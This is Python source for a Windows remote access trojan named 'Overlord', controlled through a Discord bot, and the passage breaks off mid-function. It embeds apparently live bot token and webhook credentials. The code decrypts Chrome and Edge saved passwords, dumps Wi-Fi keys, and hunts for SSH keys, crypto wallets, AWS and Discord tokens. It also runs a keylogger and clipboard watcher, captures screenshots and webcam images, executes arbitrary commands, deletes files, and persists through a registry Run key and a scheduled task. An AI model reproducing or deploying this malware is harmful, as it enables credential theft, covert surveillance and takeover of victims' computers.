import os
import sys
import subprocess
import importlib
import re
import json
import sqlite3
import win32crypt
import shutil

# ================================================================
# AUTO-INSTALL DEPENDENCIES
# ================================================================
REQUIRED_PACKAGES = [
    'discord.py',
    'requests',
    'pillow',
    'opencv-python',
    'pynput',
    'psutil',
    'pywin32',
    'sounddevice',
    'numpy'
]

def install_missing():
    for pkg in REQUIRED_PACKAGES:
        import_name = pkg.replace('-', '_')
        if pkg == 'opencv-python':
            import_name = 'cv2'
        try:
            __import__(import_name)
        except ImportError:
            print(f"[*] Installing missing package: {pkg}")
            subprocess.check_call(
                [sys.executable, '-m', 'pip', 'install', pkg, '--quiet'],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL
            )

install_missing()

# ================================================================
# NOW IMPORT REST
# ================================================================
import time
import json
import requests
import discord
from discord.ext import commands
import threading
import socket
import platform
import datetime
import webbrowser
import random
import string
import tempfile
from pathlib import Path
import winreg

# ================================================================
# CONFIG — YOUR VALUES
# ================================================================
DISCORD_BOT_TOKEN = "MTUwMjYwMjk5MzIwNjQyNzY3OA.Gi0ybe.HGkYjhOsdRPbiMwfD2xAJ1_w4L9VoDz-gHEMIo"
DISCORD_WEBHOOK = "https://discord.com/api/webhooks/1533538549398376518/sl9CalMEzzHCYA1XIDcUClYU9zKCU1hfOxTf3iI7mrTyyWtdHzInaGBfnivrBJnLGrUp"
COMMAND_CHANNEL_ID = 1533282998823288865

# ================================================================
# STATE
# ================================================================
hostname = socket.gethostname()
username = os.getlogin()
script_path = sys.argv[0]
running = True
command_history = []
keylog_running = False
keylog_data = []
clipboard_log = []
WEBHOOK_SILENT = True  # Set to True to mute webhook, False to enable

# ================================================================
# HELPERS
# ================================================================
def send_webhook(content, embed_fields=None, files=None):
    """Only sends if WEBHOOK_SILENT is False."""
    if WEBHOOK_SILENT:
        return
    try:
        data = {"content": content}
        if embed_fields:
            embed = {
                "title": "📡 Overlord Response",
                "color": 0x00ff88,
                "timestamp": datetime.datetime.now().isoformat(),
                "fields": embed_fields,
                "footer": {"text": f"{hostname} | {username}"}
            }
            data["embeds"] = [embed]
        if files:
            requests.post(DISCORD_WEBHOOK, data={"payload_json": json.dumps(data)}, files=files, timeout=10)
        else:
            requests.post(DISCORD_WEBHOOK, json=data, timeout=10)
    except:
        pass

def get_public_ip():
    try:
        return requests.get('https://api.ipify.org', timeout=5).text.strip()
    except:
        return "Unavailable"

def run_cmd(command):
    try:
        result = subprocess.run(command, shell=True, capture_output=True, text=True, timeout=30)
        return result.stdout + result.stderr
    except:
        return "Command execution failed."

def get_system_info():
    try:
        import psutil
        info = {
            "hostname": hostname,
            "username": username,
            "public_ip": get_public_ip(),
            "os": platform.system() + " " + platform.release(),
            "architecture": platform.machine(),
            "cpu": platform.processor() or "Unknown",
            "cores": os.cpu_count(),
            "ram": f"{round(psutil.virtual_memory().total / (1024**3), 2)} GB",
            "disk": f"{round(psutil.disk_usage('C:').free / (1024**3), 2)} GB free"
        }
    except:
        info = {
            "hostname": hostname,
            "username": username,
            "public_ip": get_public_ip(),
            "os": platform.system() + " " + platform.release(),
            "cpu": "Unknown",
            "cores": os.cpu_count()
        }
    return info

# ================================================================
# KEYBOARD LOGGER
# ================================================================
def keylog_callback(key):
    global keylog_data
    try:
        if hasattr(key, 'char') and key.char is not None:
            keylog_data.append(key.char)
        else:
            keylog_data.append(f' [{key}] ')
    except:
        pass

def start_keylogger():
    global keylog_running, keylog_data
    if keylog_running:
        return "Keylogger already running."
    try:
        from pynput import keyboard
        keylog_running = True
        keylog_data = []
        listener = keyboard.Listener(on_press=keylog_callback)
        listener.start()
        threading.Thread(target=lambda: listener.join(), daemon=True).start()
        return "✅ Keylogger started."
    except ImportError:
        return "❌ pynput not installed. Run: pip install pynput"

def stop_keylogger():
    global keylog_running
    if not keylog_running:
        return "Keylogger not running."
    keylog_running = False
    return "⏹️ Keylogger stopped."

def get_keylog():
    global keylog_data
    if not keylog_data:
        return "No keystrokes logged."
    log = ''.join(keylog_data)
    keylog_data = []
    return f"📝 **Keystrokes:**\n```\n{log[:1900]}\n```"

# ================================================================
# CREDENTIAL SEARCH FUNCTIONS
# ================================================================
def search_for_tokens(file_path, patterns):
    """Search a file for regex patterns."""
    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
        matches = []
        for pattern in patterns:
            for match in re.finditer(pattern, content):
                matches.append(match.group(0))
        return matches
    except:
        return []

def find_crypto_wallets():
    """Search for crypto wallet files."""
    wallet_extensions = ['.wallet', '.dat', '.key', '.json', '.txt']
    wallet_keywords = ['wallet', 'bitcoin', 'ethereum', 'monero', 'cardano', 'solana', 'seed', 'mnemonic']
    found = []
    search_paths = [
        os.path.expanduser('~'),
        os.path.expanduser('~') + '\\AppData\\Roaming',
        os.path.expanduser('~') + '\\Documents',
        os.path.expanduser('~') + '\\Desktop'
    ]
    for path in search_paths:
        if not os.path.exists(path):
            continue
        for root, dirs, files in os.walk(path):
            for file in files:
                file_lower = file.lower()
                if any(ext in file_lower for ext in wallet_extensions):
                    if any(keyword in file_lower for keyword in wallet_keywords):
                        try:
                            full_path = os.path.join(root, file)
                            size = os.path.getsize(full_path)
                            if size < 1024 * 1024:  # Under 1MB
                                found.append(full_path)
                        except:
                            pass
            break  # Only one level deep to avoid massive scans
    return found[:20]

def find_ssh_keys():
    """Find SSH keys."""
    ssh_path = os.path.expanduser('~') + '\\.ssh'
    keys = []
    if os.path.exists(ssh_path):
        for file in os.listdir(ssh_path):
            if file.endswith(('.pub', 'id_rsa', 'id_ed25519', 'id_dsa')):
                keys.append(os.path.join(ssh_path, file))
    return keys

def find_api_tokens():
    """Search common files for API tokens."""
    token_patterns = [
        r'[A-Za-z0-9_\-]{40,}',  # Generic API keys
        r'sk_live_[A-Za-z0-9]{24,}',  # Stripe
        r'ghp_[A-Za-z0-9]{36,}',  # GitHub
        r'AKIA[0-9A-Z]{16,}',  # AWS
        r'Bearer [A-Za-z0-9_\-\.]+',  # Bearer tokens
        r'Authorization: [A-Za-z0-9_\-\.]+',
        r'token[\s:=]+[A-Za-z0-9_\-\.]+',
        r'api_key[\s:=]+[A-Za-z0-9_\-\.]+',
        r'secret[\s:=]+[A-Za-z0-9_\-\.]+'
    ]
    found = []
    search_files = [
        os.path.expanduser('~') + '\\.env',
        os.path.expanduser('~') + '\\AppData\\Local\\Programs\\',
        os.path.expanduser('~') + '\\Documents\\config.json',
        os.path.expanduser('~') + '\\Desktop\\'
    ]
    for path in search_files:
        if os.path.isfile(path):
            matches = search_for_tokens(path, token_patterns)
            if matches:
                found.extend(matches)
    return found[:20]

# ================================================================
# DISCORD BOT SETUP
# ================================================================
intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix='!', intents=intents)

# ================================================================
# COMMAND HANDLER — FULL EXPANDED
# ================================================================
def handle_command(cmd, args):
    global running, command_history, clipboard_log, keylog_data
    response = ""
    embed_fields = []
    files = None
    
    # ============================================================
    # SYSTEM INFORMATION (10 commands)
    # ============================================================
    if cmd == "help":
        cmd_list = "\n".join([f"`!{c}`" for c in sorted(CMD_DICT.keys())])
        response = f"**📋 Available Commands ({len(CMD_DICT)}):**\n{cmd_list}"
    
    elif cmd == "info":
        info = get_system_info()
        response = "**💻 System Information**"
        embed_fields = [{"name": k, "value": str(v), "inline": True} for k, v in info.items()]
    
    elif cmd == "sysinfo":
        info = get_system_info()
        output = "**📊 System Info:**\n"
        for k, v in info.items():
            output += f"**{k}:** {v}\n"
        response = output
    
    elif cmd == "ip":
        response = f"🌐 Public IP: {get_public_ip()}"
    
    elif cmd == "uptime":
        try:
            import psutil
            uptime = time.time() - psutil.boot_time()
            days, rem = divmod(uptime, 86400)
            hours, rem = divmod(rem, 3600)
            minutes, _ = divmod(rem, 60)
            response = f"⏱️ Uptime: {int(days)}d {int(hours)}h {int(minutes)}m"
        except:
            response = "❌ psutil not installed."
    
    elif cmd == "ping":
        response = "🏓 Pong!"
    
    elif cmd == "whoami":
        response = f"👤 {username} @ {hostname}"
    
    elif cmd == "date":
        response = f"📅 {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
    
    elif cmd == "env" or cmd == "env_vars":
        env_list = "\n".join([f"{k}={v}" for k, v in list(os.environ.items())[:30]])
        response = f"📋 **Environment Variables:**\n```\n{env_list}\n```"
    
    elif cmd == "ps" or cmd == "tasklist":
        try:
            import psutil
            procs = []
            for p in psutil.process_iter(['pid', 'name', 'cpu_percent', 'memory_percent']):
                try:
                    procs.append(f"{p.info['pid']}: {p.info['name']} (CPU: {p.info['cpu_percent']:.1f}%, MEM: {p.info['memory_percent']:.1f}%)")
                except:
                    pass
            response = "📊 **Processes:**\n" + "\n".join(procs[:50])
        except:
            response = "❌ psutil not installed."
    
    elif cmd == "kill":
        if not args:
            response = "⚠️ Usage: !kill <PID>"
        else:
            try:
                import psutil
                p = psutil.Process(int(args[0]))
                p.terminate()
                response = f"💀 Terminated process: {args[0]}"
            except:
                response = f"❌ Could not kill process: {args[0]}"
    
    # ============================================================
    # CREDENTIALS — 20+ COMMANDS (NEW)
    # ============================================================
    elif cmd in ["passwords_all", "all_passwords", "password", "passwords"]:
        output = "🔐 **All Credentials:**\n"
        # Wi-Fi
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'], capture_output=True, text=True)
            profiles = []
            for line in result.stdout.split('\n'):
                if 'All User Profile' in line:
                    profiles.append(line.split(':')[1].strip())
            if profiles:
                output += "📶 **Wi-Fi:**\n"
                for ssid in profiles[:5]:
                    try:
                        pwd_result = subprocess.run(['netsh', 'wlan', 'show', 'profile', ssid, 'key=clear'], capture_output=True, text=True)
                        for line in pwd_result.stdout.split('\n'):
                            if 'Key Content' in line:
                                pwd = line.split(':')[1].strip()
                                output += f"{ssid}: {pwd}\n"
                                break
                    except:
                        pass
        except:
            output += "Wi-Fi: Unable to retrieve.\n"
        # Windows Credentials
        try:
            result = run_cmd('cmdkey /list')
            lines = result.split('\n')
            targets = [line.split('Target:')[1].strip() for line in lines if 'Target:' in line]
            if targets:
                output += "🪟 **Windows Credentials:**\n" + "\n".join(targets[:5]) + "\n"
        except:
            pass
        # Chrome
        try:
            chrome_path = os.path.expanduser('~') + r'\AppData\Local\Google\Chrome\User Data\Default\Login Data'
            if os.path.exists(chrome_path):
                conn = sqlite3.connect(chrome_path)
                cursor = conn.cursor()
                cursor.execute('SELECT origin_url, username_value, password_value FROM logins')
                data = cursor.fetchall()
                conn.close()
                if data:
                    output += "🌐 **Chrome:**\n"
                    for url, user, enc_pass in data[:3]:
                        try:
                            decrypted = win32crypt.CryptUnprotectData(enc_pass, None, None, None, 0)[1].decode('utf-8')
                            output += f"{url} | {user} | {decrypted}\n"
                        except:
                            output += f"{url} | {user} | [Encrypted]\n"
        except:
            pass
        response = output[:1900]
    
    elif cmd in ["wifi_all", "wifipass"]:
        if cmd == "wifipass" and args:
            ssid = args[0]
            try:
                result = subprocess.run(['netsh', 'wlan', 'show', 'profile', ssid, 'key=clear'], capture_output=True, text=True)
                for line in result.stdout.split('\n'):
                    if 'Key Content' in line:
                        pwd = line.split(':')[1].strip()
                        response = f"🔑 Password for `{ssid}`: `{pwd}`"
                        break
                else:
                    response = f"❌ No password found for `{ssid}`"
            except:
                response = f"❌ Could not get password for `{ssid}`"
        else:
            try:
                result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'], capture_output=True, text=True)
                profiles = []
                for line in result.stdout.split('\n'):
                    if 'All User Profile' in line:
                        profiles.append(line.split(':')[1].strip())
                if not profiles:
                    response = "No Wi-Fi profiles found."
                else:
                    output = "📶 **All Wi-Fi Passwords:**\n"
                    for ssid in profiles[:10]:
                        try:
                            pwd_result = subprocess.run(['netsh', 'wlan', 'show', 'profile', ssid, 'key=clear'], capture_output=True, text=True)
                            for line in pwd_result.stdout.split('\n'):
                                if 'Key Content' in line:
                                    pwd = line.split(':')[1].strip()
                                    output += f"{ssid}: {pwd}\n"
                                    break
                        except:
                            output += f"{ssid}: [Could not retrieve]\n"
                    response = output[:1900]
            except:
                response = "❌ Could not retrieve Wi-Fi passwords."
    
    elif cmd in ["windows_creds", "credential_manager", "credential_manager"]:
        try:
            result = run_cmd('cmdkey /list')
            response = f"🪟 **Windows Credentials:**\n```\n{result[:1500]}\n```"
        except:
            response = "❌ Could not list credentials."
    
    elif cmd in ["browser_pass", "browser_passwords", "googlepass", "chrome_pass"]:
        output = "🌐 **Google/Chrome Passwords:**\n"
        try:
            chrome_path = os.path.expanduser('~') + r'\AppData\Local\Google\Chrome\User Data\Default\Login Data'
            if not os.path.exists(chrome_path):
                response = "❌ Chrome Login Data not found."
            else:
                conn = sqlite3.connect(chrome_path)
                cursor = conn.cursor()
                cursor.execute('SELECT origin_url, username_value, password_value FROM logins')
                data = cursor.fetchall()
                conn.close()
                if not data:
                    response = "No passwords found in Chrome."
                else:
                    for url, user, enc_pass in data[:10]:
                        try:
                            decrypted = win32crypt.CryptUnprotectData(enc_pass, None, None, None, 0)[1].decode('utf-8')
                            output += f"{url} | {user} | {decrypted}\n"
                        except:
                            output += f"{url} | {user} | [Encrypted]\n"
                    response = output[:1900]
        except Exception as e:
            response = f"❌ Chrome extraction failed: {str(e)}"
    
    elif cmd == "edge_pass":
        try:
            edge_path = os.path.expanduser('~') + r'\AppData\Local\Microsoft\Edge\User Data\Default\Login Data'
            if not os.path.exists(edge_path):
                response = "❌ Edge Login Data not found."
            else:
                conn = sqlite3.connect(edge_path)
                cursor = conn.cursor()
                cursor.execute('SELECT origin_url, username_value, password_value FROM logins')
                data = cursor.fetchall()
                conn.close()
                if not data:
                    response = "No passwords found in Edge."
                else:
                    output = "🔑 **Edge Passwords:**\n"
                    for url, user, enc_pass in data[:10]:
                        try:
                            decrypted = win32crypt.CryptUnprotectData(enc_pass, None, None, None, 0)[1].decode('utf-8')
                            output += f"{url} | {user} | {decrypted}\n"
                        except:
                            output += f"{url} | {user} | [Encrypted]\n"
                    response = output[:1900]
        except Exception as e:
            response = f"❌ Edge extraction failed: {str(e)}"
    
    elif cmd == "firefox_pass":
        response = "⚠️ Firefox password extraction requires third-party tools. Use `!exec firefox_decrypt`."
    
    elif cmd == "ssh_keys":
        keys = find_ssh_keys()
        if keys:
            response = f"🔑 **SSH Keys Found:**\n" + "\n".join(keys)
        else:
            response = "No SSH keys found."
    
    elif cmd == "cryptopass" or cmd == "crypto_wallets":
        wallets = find_crypto_wallets()
        if wallets:
            response = f"💰 **Crypto Wallets Found:**\n" + "\n".join(wallets[:10])
        else:
            response = "No crypto wallets found."
    
    elif cmd == "api_tokens" or cmd == "tokens":
        tokens = find_api_tokens()
        if tokens:
            response = f"🔑 **API Tokens Found:**\n" + "\n".join(tokens[:10])
        else:
            response = "No API tokens found."
    
    elif cmd == "discord_token":
        # Search for Discord tokens in common locations
        patterns = [r'[A-Za-z0-9_\-]{24,}\.[A-Za-z0-9_\-]{6,}\.[A-Za-z0-9_\-]{24,}']
        found = []
        search_paths = [os.path.expanduser('~') + '\\AppData\\Roaming\\discord', os.path.expanduser('~') + '\\Documents']
        for path in search_paths:
            if os.path.exists(path):
                for root, dirs, files in os.walk(path):
                    for file in files:
                        if file.endswith(('.log', '.txt', '.json')):
                            full_path = os.path.join(root, file)
                            matches = search_for_tokens(full_path, patterns)
                            if matches:
                                found.extend(matches)
        if found:
            response = f"🎫 **Discord Tokens Found:**\n" + "\n".join(found[:5])
        else:
            response = "No Discord tokens found."
    
    elif cmd == "aws_keys":
        patterns = [r'AKIA[0-9A-Z]{16,}', r'AWS[A-Z0-9]{16,}']
        found = []
        search_paths = [os.path.expanduser('~') + '\\.aws\\credentials', os.path.expanduser('~') + '\\Documents']
        for path in search_paths:
            if os.path.exists(path):
                matches = search_for_tokens(path, patterns)
                if matches:
                    found.extend(matches)
        if found:
            response = f"☁️ **AWS Keys Found:**\n" + "\n".join(found[:5])
        else:
            response = "No AWS keys found."
    
    elif cmd == "env_secrets":
        secrets = []
        for key, value in os.environ.items():
            if any(secret in key.lower() for secret in ['key', 'secret', 'token', 'pass', 'auth', 'api']):
                if value and len(value) > 5:
                    secrets.append(f"{key}={value[:20]}...")
        if secrets:
            response = "🔐 **Environment Secrets:**\n" + "\n".join(secrets[:15])
        else:
            response = "No environment secrets found."
    
    elif cmd == "registry_creds":
        try:
            response = "📝 **Registry Credentials:**\n"
            key_paths = [
                r"Software\Microsoft\Windows\CurrentVersion\Authentication\LogonUI",
                r"Software\Microsoft\Windows\CurrentVersion\Credentials",
                r"Software\Microsoft\Windows NT\CurrentVersion\Winlogon"
            ]
            for path in key_paths:
                try:
                    key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, path, 0, winreg.KEY_READ)
                    i = 0
                    while True:
                        try:
                            name, value, _ = winreg.EnumValue(key, i)
                            if any(cred in name.lower() for cred in ['user', 'pass', 'cred', 'login']):
                                response += f"{path}\\{name}: {str(value)[:50]}\n"
                            i += 1
                        except WindowsError:
                            break
                    winreg.CloseKey(key)
                except:
                    pass
            if response == "📝 **Registry Credentials:**\n":
                response = "No registry credentials found."
        except:
            response = "❌ Could not read registry credentials."
    
    # ============================================================
    # PRANKS & CHAOS (existing)
    # ============================================================
    elif cmd == "speak":
        if not args:
            response = "⚠️ Usage: !speak <message>"
        else:
            try:
                subprocess.run(['powershell', '-Command', f'Add-Type -AssemblyName System.Speech; (New-Object System.Speech.Synthesis.SpeechSynthesizer).Speak("{ " ".join(args) }")'], capture_output=True)
                response = f"🗣️ Speaking: {' '.join(args)}"
            except:
                response = "❌ Could not speak."
    
    elif cmd == "scream":
        try:
            import winsound
            def scream():
                for _ in range(10):
                    winsound.Beep(2000, 500)
                    time.sleep(0.1)
            threading.Thread(target=scream, daemon=True).start()
            response = "🔊 Scream activated!"
        except:
            response = "❌ Could not scream."
    
    elif cmd == "popup":
        if not args:
            response = "⚠️ Usage: !popup <message>"
        else:
            try:
                import ctypes
                ctypes.windll.user32.MessageBoxW(0, ' '.join(args), 'System Alert', 0)
                response = f"📢 Popup shown: {' '.join(args)}"
            except:
                response = "❌ Could not show popup."
    
    elif cmd == "typing":
        if not args:
            response = "⚠️ Usage: !typing <text>"
        else:
            try:
                import pyautogui
                pyautogui.write(' '.join(args), interval=0.05)
                response = f"⌨️ Typed: {' '.join(args)}"
            except:
                response = "❌ Could not type."
    
    elif cmd == "cursor_chaos":
        try:
            import pyautogui
            def move_cursor():
                for _ in range(50):
                    x = random.randint(0, 1920)
                    y = random.randint(0, 1080)
                    pyautogui.moveTo(x, y, duration=0.1)
            threading.Thread(target=move_cursor, daemon=True).start()
            response = "🖱️ Cursor chaos activated!"
        except:
            response = "❌ Could not move cursor."
    
    elif cmd == "open_websites":
        websites = ['https://www.youtube.com', 'https://www.google.com', 'https://www.wikipedia.org', 'https://www.reddit.com']
        for site in websites:
            webbrowser.open(site)
        response = "🌐 Opened multiple websites!"
    
    elif cmd == "notify":
        if not args:
            response = "⚠️ Usage: !notify <title> | <message>"
        else:
            try:
                parts = ' '.join(args).split('|')
                title = parts[0].strip()
                msg = parts[1].strip() if len(parts) > 1 else "Notification"
                subprocess.run(['powershell', '-Command', f'[System.Windows.Forms.MessageBox]::Show("{msg}", "{title}")'], capture_output=True)
                response = f"🔔 Notification sent: {title}"
            except:
                response = "❌ Could not send notification."
    
    elif cmd == "matrix":
        try:
            subprocess.Popen('start cmd /k "color 0a && echo Matrix mode... && ping -n 10 127.0.0.1 >nul"', shell=True)
            response = "💻 Matrix mode activated!"
        except:
            response = "❌ Could not start matrix."
    
    # ============================================================
    # FILE OPERATIONS (existing)
    # ============================================================
    elif cmd in ["ls", "dir"]:
        path = args[0] if args else "."
        try:
            files_list = os.listdir(path)
            response = f"📂 **Contents of `{path}`:**\n" + "\n".join(files_list[:50])
        except:
            response = f"❌ Could not list directory: {path}"
    
    elif cmd == "cd":
        try:
            os.chdir(args[0] if args else ".")
            response = f"📂 Changed directory to: {os.getcwd()}"
        except:
            response = f"❌ Could not change directory to: {args[0] if args else '.'}"
    
    elif cmd == "pwd":
        response = f"📂 Current directory: {os.getcwd()}"
    
    elif cmd in ["cat", "type"]:
        if not args:
            response = "⚠️ Usage: !cat <file_path>"
        else:
            try:
                with open(args[0], 'r', encoding='utf-8') as f:
                    content = f.read()
                    response = f"📄 **File: {args[0]}**\n```\n{content[:1900]}\n```"
            except:
                response = f"❌ Could not read file: {args[0]}"
    
    elif cmd == "download":
        if len(args) < 2:
            response = "⚠️ Usage: !download <url> <save_path>"
        else:
            try:
                r = requests.get(args[0], stream=True)
                with open(args[1], 'wb') as f:
                    for chunk in r.iter_content(chunk_size=8192):
                        f.write(chunk)
                response = f"✅ Downloaded: {args[0]} → {args[1]}"
            except:
                response = f"❌ Download failed: {args[0]}"
    
    elif cmd == "upload":
        if not args:
            response = "⚠️ Usage: !upload <file_path>"
        else:
            try:
                files = {'file': (os.path.basename(args[0]), open(args[0], 'rb'))}
                response = f"📤 Uploading: {args[0]}"
            except:
                response = f"❌ Could not upload: {args[0]}"
    
    elif cmd in ["delete", "rm"]:
        if not args:
            response = "⚠️ Usage: !delete <file_path>"
        else:
            try:
                if os.path.isfile(args[0]):
                    os.remove(args[0])
                    response = f"🗑️ Deleted file: {args[0]}"
                elif os.path.isdir(args[0]):
                    shutil.rmtree(args[0])
                    response = f"🗑️ Deleted directory: {args[0]}"
                else:
                    response = f"❌ Not found: {args[0]}"
            except:
                response = f"❌ Could not delete: {args[0]}"
    
    elif cmd in ["move", "mv"]:
        if len(args) < 2:
            response = "⚠️ Usage: !move <source> <destination>"
        else:
            try:
                shutil.move(args[0], args[1])
                response = f"✅ Moved: {args[0]} → {args[1]}"
            except:
                response = f"❌ Could not move: {args[0]} → {args[1]}"
    
    elif cmd in ["copy", "cp"]:
        if len(args) < 2:
            response = "⚠️ Usage: !copy <source> <destination>"
        else:
            try:
                shutil.copy2(args[0], args[1])
                response = f"✅ Copied: {args[0]} → {args[1]}"
            except:
                response = f"❌ Could not copy: {args[0]} → {args[1]}"
    
    elif cmd in ["find", "search"]:
        if not args:
            response = "⚠️ Usage: !find <filename>"
        else:
            try:
                result = subprocess.run(f'where /r C:\\ {args[0]}', shell=True, capture_output=True, text=True, timeout=30)
                results = result.stdout.strip().split('\n')[:20]
                response = f"🔍 **Found {len(results)} matches:**\n" + "\n".join(results)
            except:
                response = f"❌ Search failed for: {args[0]}"
    
    elif cmd == "mkdir":
        if not args:
            response = "⚠️ Usage: !mkdir <folder_name>"
        else:
            try:
                os.makedirs(args[0], exist_ok=True)
                response = f"📁 Created directory: {args[0]}"
            except:
                response = f"❌ Could not create directory: {args[0]}"
    
    elif cmd == "rmdir":
        if not args:
            response = "⚠️ Usage: !rmdir <folder_name>"
        else:
            try:
                os.rmdir(args[0])
                response = f"🗑️ Removed directory: {args[0]}"
            except:
                response = f"❌ Could not remove directory: {args[0]}"
    
    elif cmd == "rename":
        if len(args) < 2:
            response = "⚠️ Usage: !rename <old_name> <new_name>"
        else:
            try:
                os.rename(args[0], args[1])
                response = f"✅ Renamed: {args[0]} → {args[1]}"
            except:
                response = f"❌ Could not rename: {args[0]} → {args[1]}"
    
    # ============================================================
    # PROCESS MANAGEMENT (existing)
    # ============================================================
    elif cmd in ["start", "run"]:
        if not args:
            response = "⚠️ Usage: !start <program>"
        else:
            try:
                subprocess.Popen(' '.join(args), shell=True)
                response = f"✅ Started: {' '.join(args)}"
            except:
                response = f"❌ Could not start: {' '.join(args)}"
    
    elif cmd == "taskkill":
        if not args:
            response = "⚠️ Usage: !taskkill <process_name>"
        else:
            try:
                subprocess.run(f'taskkill /f /im {args[0]}', shell=True, capture_output=True)
                response = f"💀 Terminated all processes: {args[0]}"
            except:
                response = f"❌ Could not terminate: {args[0]}"
    
    # ============================================================
    # SCREENSHOT & WEBCAM (existing)
    # ============================================================
    elif cmd == "screenshot":
        try:
            from PIL import ImageGrab
            temp_path = os.path.join(tempfile.gettempdir(), 'screenshot.png')
            ImageGrab.grab().save(temp_path)
            files = {'file': (temp_path, open(temp_path, 'rb'))}
            response = "📸 Screenshot captured."
        except ImportError:
            response = "❌ Pillow not installed. Run: pip install pillow"
        except:
            response = "❌ Screenshot failed."
    
    elif cmd == "webcam":
        try:
            import cv2
            cap = cv2.VideoCapture(0)
            ret, frame = cap.read()
            cap.release()
            if ret:
                temp_path = os.path.join(tempfile.gettempdir(), 'webcam.jpg')
                cv2.imwrite(temp_path, frame)
                files = {'file': (temp_path, open(temp_path, 'rb'))}
                response = "📷 Webcam photo captured."
            else:
                response = "❌ Webcam not accessible."
        except ImportError:
            response = "❌ OpenCV not installed. Run: pip install opencv-python"
        except:
            response = "❌ Webcam failed."
    
    # ============================================================
    # KEYBOARD LOGGER (existing)
    # ============================================================
    elif cmd == "keylog_start":
        response = start_keylogger()
    
    elif cmd == "keylog_stop":
        response = stop_keylogger()
    
    elif cmd == "keylog_get":
        response = get_keylog()
    
    # ============================================================
    # CLIPBOARD (existing)
    # ============================================================
    elif cmd == "clipboard":
        try:
            import win32clipboard
            import win32con
            win32clipboard.OpenClipboard()
            data = win32clipboard.GetClipboardData(win32con.CF_TEXT)
            win32clipboard.CloseClipboard()
            if isinstance(data, bytes):
                data = data.decode('utf-8')
            response = f"📋 **Clipboard:**\n```\n{data[:1000]}\n```"
        except:
            response = "❌ Could not read clipboard."
    
    elif cmd == "clipboard_set":
        if not args:
            response = "⚠️ Usage: !clipboard_set <text>"
        else:
            try:
                import win32clipboard
                win32clipboard.OpenClipboard()
                win32clipboard.EmptyClipboard()
                win32clipboard.SetClipboardText(' '.join(args))
                win32clipboard.CloseClipboard()
                response = f"✅ Clipboard set to: {' '.join(args)}"
            except:
                response = "❌ Could not set clipboard."
    
    elif cmd == "clipboard_clear":
        try:
            import win32clipboard
            win32clipboard.OpenClipboard()
            win32clipboard.EmptyClipboard()
            win32clipboard.CloseClipboard()
            response = "🧹 Clipboard cleared."
        except:
            response = "❌ Could not clear clipboard."
    
    elif cmd == "clipboard_watch":
        try:
            import win32clipboard
            import win32con
            def watch():
                last = ""
                while True:
                    try:
                        win32clipboard.OpenClipboard()
                        data = win32clipboard.GetClipboardData(win32con.CF_TEXT)
                        win32clipboard.CloseClipboard()
                        if isinstance(data, bytes):
                            data = data.decode('utf-8')
                        if data != last and data:
                            clipboard_log.append(f"[{datetime.datetime.now()}] {data[:100]}")
                            last = data
                    except:
                        pass
                    time.sleep(2)
            threading.Thread(target=watch, daemon=True).start()
            response = "👁️ Clipboard watcher started."
        except:
            response = "❌ Could not start watcher."
    
    elif cmd == "clipboard_log":
        if not clipboard_log:
            response = "No clipboard history."
        else:
            response = "📋 **Clipboard History:**\n" + "\n".join(clipboard_log[-10:])
    
    # ============================================================
    # REGISTRY (existing)
    # ============================================================
    elif cmd == "reg_read":
        if len(args) < 2:
            response = "⚠️ Usage: !reg_read <key> <value>"
        else:
            try:
                import winreg
                key = winreg.HKEY_CURRENT_USER
                handle = winreg.OpenKey(key, args[0])
                value, _ = winreg.QueryValueEx(handle, args[1])
                winreg.CloseKey(handle)
                response = f"📝 Registry: `{args[0]}` → `{args[1]}` = `{value}`"
            except:
                response = f"❌ Could not read registry: {args[0]} → {args[1]}"
    
    elif cmd == "reg_write":
        if len(args) < 3:
            response = "⚠️ Usage: !reg_write <key> <value> <data>"
        else:
            try:
                import winreg
                key = winreg.HKEY_CURRENT_USER
                handle = winreg.CreateKey(key, args[0])
                winreg.SetValueEx(handle, args[1], 0, winreg.REG_SZ, ' '.join(args[2:]))
                winreg.CloseKey(handle)
                response = f"✅ Registry written: `{args[0]}` → `{args[1]}` = `{' '.join(args[2:])}`"
            except:
                response = f"❌ Could not write registry: {args[0]} → {args[1]}"
    
    elif cmd == "reg_delete":
        if len(args) < 2:
            response = "⚠️ Usage: !reg_delete <key> <value>"
        else:
            try:
                import winreg
                key = winreg.HKEY_CURRENT_USER
                handle = winreg.OpenKey(key, args[0], 0, winreg.KEY_SET_VALUE)
                winreg.DeleteValue(handle, args[1])
                winreg.CloseKey(handle)
                response = f"🗑️ Registry deleted: `{args[0]}` → `{args[1]}`"
            except:
                response = f"❌ Could not delete registry: {args[0]} → {args[1]}"
    
    # ============================================================
    # PERSISTENCE (existing)
    # ============================================================
    elif cmd in ["startup", "persist"]:
        try:
            import winreg
            key = winreg.HKEY_CURRENT_USER
            subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
            handle = winreg.OpenKey(key, subkey, 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(handle, "Overlord", 0, winreg.REG_SZ, f'"{sys.executable}" "{script_path}"')
            winreg.CloseKey(handle)
            response = "✅ Added to Windows Startup."
        except:
            response = "❌ Could not add to startup."
    
    elif cmd == "uninstall":
        try:
            import winreg
            key = winreg.HKEY_CURRENT_USER
            subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
            handle = winreg.OpenKey(key, subkey, 0, winreg.KEY_SET_VALUE)
            winreg.DeleteValue(handle, "Overlord")
            winreg.CloseKey(handle)
            response = "🗑️ Removed from startup."
        except:
            response = "❌ Could not remove from startup."
    
    elif cmd == "scheduled_task":
        try:
            task_name = "OverlordTask"
            subprocess.run(f'schtasks /create /tn "{task_name}" /tr "{sys.executable} {script_path}" /sc onlogon /f', shell=True, capture_output=True)
            response = f"✅ Scheduled task created: {task_name}"
        except:
            response = "❌ Could not create scheduled task."
    
    # ============================================================
    # NETWORK (existing)
    # ============================================================
    elif cmd == "wifi":
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'], capture_output=True, text=True)
            profiles = []
            for line in result.stdout.split('\n'):
                if 'All User Profile' in line:
                    profiles.append(line.split(':')[1].strip())
